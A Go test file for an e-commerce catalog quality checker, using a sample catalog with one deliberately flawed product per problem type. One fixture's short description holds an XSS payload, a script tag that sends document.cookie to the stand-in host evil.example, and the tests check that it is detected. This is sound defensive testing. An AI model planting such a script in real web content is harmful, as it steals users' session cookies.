package quality

import (
	"context"
	"encoding/json"
	"reflect"
	"testing"
	"time"
)

const resourceAttrs = `"@type": "ion:IONTradeResource",
      "@context": "https://schema.ion.id/release1/schema/extension/trade/TradeResource/v1/context.jsonld",
      "availability": {"status": "IN_STOCK"}`

// contentCatalog has one product per content problem, plus one clean one.
var contentCatalog = `{
  "id": "bpp.example.com/cat-content",
  "descriptor": {"name": "Content"},
  "provider": {"id": "provider-1", "descriptor": {"name": "Toko Contoh"}},
  "resources": [
    {"id": "phone", "descriptor": {"name": "Samsung Galaxy S24 128GB", "shortDesc": "Flagship phone with 128GB storage and 5G",
      "mediaFile": [{"uri": "https://img.example.com/phone.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `, "specifications": "- Storage: 64GB\n- Network: 5G"}},
    {"id": "spam", "descriptor": {"name": "!!!@@@ Best Mobile ###$$$", "shortDesc": "A phone",
      "mediaFile": [{"uri": "https://img.example.com/broken.jpg"}, {"uri": "https://img.example.com/corrupt.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `}},
    {"id": "weed", "descriptor": {"name": "Ganja kering 10 gr", "shortDesc": "Dried leaves",
      "mediaFile": [{"uri": "https://img.example.com/blurry.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `}},
    {"id": "xss", "descriptor": {"name": "Kaos Polos Hitam", "shortDesc": "<script>fetch('//evil.example/c?'+document.cookie)</script>",
      "mediaFile": [{"uri": "https://img.example.com/coffee.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `}},
    {"id": "beer", "descriptor": {"name": "Bintang Beer 330ml", "shortDesc": "Cold beer",
      "mediaFile": [{"uri": "https://img.example.com/tiny.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `, "physical": {"weight": {"unitCode": "ML", "unitQuantity": 330}}}},
    {"id": "coffee", "descriptor": {"name": "Kopi Arabika Gayo 250g", "shortDesc": "Medium roast beans",
      "mediaFile": [{"uri": "https://img.example.com/coffee.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `, "physical": {"weight": {"unitCode": "G", "unitQuantity": 250}}, "specifications": "- Net weight: 250 g"}},
    {"id": "coffee-again", "descriptor": {"name": "Kopi  Arabika Gayo 250g!", "shortDesc": "Medium roast beans.",
      "mediaFile": [{"uri": "https://img.example.com/coffee.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `}},
    {"id": "coffee", "descriptor": {"name": "Kopi Robusta 1kg", "shortDesc": "Dark roast",
      "mediaFile": [{"uri": "https://img.example.com/coffee.jpg"}]},
     "resourceAttributes": {` + resourceAttrs + `}}
  ],
  "offers": []
}`

func ok(sharpness float64) map[string]any {
	return map[string]any{"reachable": true, "status": 200, "decoded": true, "format": "jpeg", "width": 800, "height": 800, "sharpness": sharpness}
}

var contentFacts = map[string]any{
	"capabilities": map[string]any{"media": true, "judge": true},
	"media": map[string]any{
		"https://img.example.com/phone.jpg":   ok(900),
		"https://img.example.com/broken.jpg":  map[string]any{"reachable": false, "status": 404, "error": "404 Not Found", "decoded": false, "sharpness": -1},
		"https://img.example.com/corrupt.jpg": map[string]any{"reachable": true, "status": 200, "error": "image data is corrupted: unexpected EOF", "decoded": false, "sharpness": -1},
		"https://img.example.com/blurry.jpg":  ok(12.5),
		"https://img.example.com/tiny.jpg":    map[string]any{"reachable": true, "decoded": true, "width": 120, "height": 90, "sharpness": 400},
		"https://img.example.com/coffee.jpg":  ok(700),
	},
	"judge": map[string]any{
		"phone": map[string]any{"imageChecked": true, "imageMatchesProduct": false, "imageReason": "The image shows an iPhone.",
			"contradictions": []any{map[string]any{"property": "storage", "specifications": "64GB", "description": "128GB"}}, "legalConcern": ""},
		"coffee-again": map[string]any{"imageChecked": true, "imageMatchesProduct": true, "imageReason": "Coffee beans.", "contradictions": []any{}, "legalConcern": "",
			"codeCheck": map[string]any{"classification": "NORMAL", "detectedType": "None", "severity": "LOW", "confidence": 0.97, "reason": "Ordinary product text.", "evidence": []any{}}},
		"xss": map[string]any{"imageChecked": true, "imageMatchesProduct": true, "imageReason": "Coffee beans.", "contradictions": []any{}, "legalConcern": "",
			"codeCheck": map[string]any{"classification": "CODE_OR_SCRIPT", "detectedType": "JavaScript", "severity": "CRITICAL", "confidence": 0.99,
				"reason": "The short description is a script tag that sends the cookie to another site.", "evidence": []any{"<script>fetch(...document.cookie)</script>"}}},
	},
}

func TestContentChecks(t *testing.T) {
	a := newAssessor(t)
	var in map[string]any
	if err := json.Unmarshal([]byte(contentCatalog), &in); err != nil {
		t.Fatal(err)
	}
	r, err := a.Assess(context.Background(), in, contentFacts, time.Now())
	if err != nil {
		t.Fatal(err)
	}

	got := map[string][]string{}
	for _, f := range r.Findings {
		if f.ItemType == "resource" {
			got[f.ItemID] = appendOnce(got[f.ItemID], f.Code)
		}
	}
	want := map[string][]string{
		"phone":        {"IMAGE_PRODUCT_MISMATCH", "SPEC_DESCRIPTION_CONFLICT", "SPEC_VALUE_CONFLICT"},
		"spam":         {"IMAGE_CORRUPTED", "IMAGE_UNREACHABLE", "TEXT_EXCESSIVE_SPECIAL_CHARACTERS"},
		"weed":         {"IMAGE_BLURRY", "PRODUCT_PROHIBITED"},
		"beer":         {"PRODUCT_RESTRICTED_NOT_AGE_GATED"},
		"coffee":       {"DUPLICATE_PRODUCT", "DUPLICATE_RESOURCE_ID"},
		"coffee-again": {"DUPLICATE_PRODUCT"},
		"xss":          {"TEXT_CODE_OR_SCRIPT", "TEXT_EXCESSIVE_SPECIAL_CHARACTERS"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("content findings\n got %v\nwant %v", got, want)
	}

	// The 4G/5G network name and the matching 330 ml must not count as
	// measurement conflicts; the 64GB vs 128GB must, with its detail.
	for _, f := range r.Findings {
		if f.Code == "SPEC_VALUE_CONFLICT" && f.ItemID == "phone" && f.Detail != "storage: specifications say [64] GB, name or description says [128] GB" {
			t.Errorf("SPEC_VALUE_CONFLICT detail = %q", f.Detail)
		}
	}

	for _, f := range r.Findings {
		if f.Code == "TEXT_CODE_OR_SCRIPT" && f.Detail != "CODE_OR_SCRIPT (JavaScript, severity CRITICAL): The short description is a script tag that sends the cookie to another site." {
			t.Errorf("TEXT_CODE_OR_SCRIPT detail = %q", f.Detail)
		}
	}

	// Products without a verdict have the judge checks reported as not
	// run, not as passed.
	for _, it := range r.Items {
		if it.ItemID == "weed" && !reflect.DeepEqual(it.NotRun, []string{"IMAGE_PRODUCT_MISMATCH", "PRODUCT_LEGALITY_CONCERN", "SPEC_DESCRIPTION_CONFLICT", "TEXT_CODE_OR_SCRIPT"}) {
			t.Errorf("weed notRun = %v", it.NotRun)
		}
		if it.ItemID == "phone" && len(it.NotRun) != 0 {
			t.Errorf("phone notRun = %v, want none", it.NotRun)
		}
	}
}

func TestContentChecksWithoutFacts(t *testing.T) {
	a := newAssessor(t)
	var in map[string]any
	if err := json.Unmarshal([]byte(goodCatalog), &in); err != nil {
		t.Fatal(err)
	}
	r, err := a.Assess(context.Background(), in, nil, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if r.Score != 100 {
		t.Errorf("score = %d, want 100: %+v", r.Score, r.Findings)
	}
	for _, it := range r.Items {
		if it.ItemType == "resource" && len(it.NotRun) != 7 {
			t.Errorf("resource notRun = %v, want the 3 image checks and the 4 judge checks", it.NotRun)
		}
	}
}

func appendOnce(list []string, s string) []string {
	for _, x := range list {
		if x == s {
			return list
		}
	}
	list = append(list, s)
	sortStrings(list)
	return list
}

func sortStrings(s []string) {
	for i := 1; i < len(s); i++ {
		for j := i; j > 0 && s[j] < s[j-1]; j-- {
			s[j], s[j-1] = s[j-1], s[j]
		}
	}
}

// The decision model's answer (facts.code) is what the code check
// reports when present, in place of the judge's codeCheck, and it runs
// the check even for products the judge did not see.
func TestCodeCheckFromDecisionModel(t *testing.T) {
	a := newAssessor(t)
	var in map[string]any
	if err := json.Unmarshal([]byte(contentCatalog), &in); err != nil {
		t.Fatal(err)
	}
	facts := map[string]any{
		"capabilities": map[string]any{"media": false, "judge": false, "code": true},
		"code": map[string]any{
			// The judge would say CODE_OR_SCRIPT for xss; without judge
			// facts here, only the decision model decides.
			"xss":   map[string]any{"classification": "CODE_OR_SCRIPT", "detectedType": "JavaScript", "severity": "HIGH", "confidence": 0.97, "reason": "Decision model: 97% likely code.", "evidence": []any{"<sc"}},
			"weed":  map[string]any{"classification": "SUSPICIOUS", "detectedType": "Suspicious pattern", "severity": "MEDIUM", "confidence": 0.4, "reason": "Needs review.", "evidence": []any{}},
			"phone": map[string]any{"classification": "NORMAL", "detectedType": "None", "severity": "LOW", "confidence": 0.99, "reason": "Ordinary text.", "evidence": []any{}},
		},
	}
	r, err := a.Assess(context.Background(), in, facts, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	details := map[string]string{}
	for _, f := range r.Findings {
		if f.Code == "TEXT_CODE_OR_SCRIPT" {
			details[f.ItemID] = f.Detail
		}
	}
	want := map[string]string{
		"xss":  "CODE_OR_SCRIPT (JavaScript, severity HIGH): Decision model: 97% likely code.",
		"weed": "SUSPICIOUS (Suspicious pattern, severity MEDIUM): Needs review.",
	}
	if !reflect.DeepEqual(details, want) {
		t.Errorf("TEXT_CODE_OR_SCRIPT findings\n got %v\nwant %v", details, want)
	}
	for _, it := range r.Items {
		has := false
		for _, c := range it.NotRun {
			has = has || c == "TEXT_CODE_OR_SCRIPT"
		}
		_, answered := facts["code"].(map[string]any)[it.ItemID]
		if it.ItemType == "resource" && has == answered {
			t.Errorf("%s: TEXT_CODE_OR_SCRIPT in notRun = %v, but the decision model answered = %v", it.ItemID, has, answered)
		}
	}

	// With both, the decision model wins over the judge's codeCheck.
	both := map[string]any{
		"capabilities": map[string]any{"judge": true, "code": true},
		"judge":        contentFacts["judge"],
		"code": map[string]any{
			"xss": map[string]any{"classification": "NORMAL", "detectedType": "None", "severity": "LOW", "confidence": 0.9, "reason": "", "evidence": []any{}},
		},
	}
	r, err = a.Assess(context.Background(), in, both, time.Now())
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range r.Findings {
		if f.Code == "TEXT_CODE_OR_SCRIPT" && f.ItemID == "xss" {
			t.Errorf("judge's codeCheck used although the decision model answered NORMAL: %q", f.Detail)
		}
	}
}
